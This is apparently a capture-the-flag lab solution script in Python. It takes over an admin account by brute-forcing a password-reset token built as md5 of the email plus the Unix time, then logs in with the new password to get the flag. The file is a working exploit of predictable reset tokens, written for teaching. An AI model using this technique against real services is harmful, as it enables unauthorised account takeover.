"""29 Password reset weakness: token = md5(email + unix_time). Request a reset for the admin,
then brute-force the few seconds around the request time."""
import hashlib
import time
import requests
from common import BASE, step, show, find_flag, done

EMAIL = "admin@lab.test"

step("Learn the token format from our own account (in a real CTF: register, request a reset, "
     "look at the emailed link). Here the source tells us md5(email + int(time))")
t0 = int(time.time())
r = requests.post(f"{BASE}/reset/request", data={"email": EMAIL})
t1 = int(time.time())
show("request", r.json())
step(f"Server time is within [{t0 - 2}, {t1 + 2}] - try each second")
for ts in range(t0 - 2, t1 + 3):
    tok = hashlib.md5(f"{EMAIL}{ts}".encode()).hexdigest()
    r = requests.post(f"{BASE}/reset/confirm", data={"token": tok, "new_password": "pwned-123"})
    print(f"    ts={ts} token={tok[:12]}... -> {r.status_code}")
    if r.ok:
        break
r = requests.post(f"{BASE}/reset/login", data={"email": EMAIL, "password": "pwned-123"})
show("login", r.json())
done(find_flag(r.text))
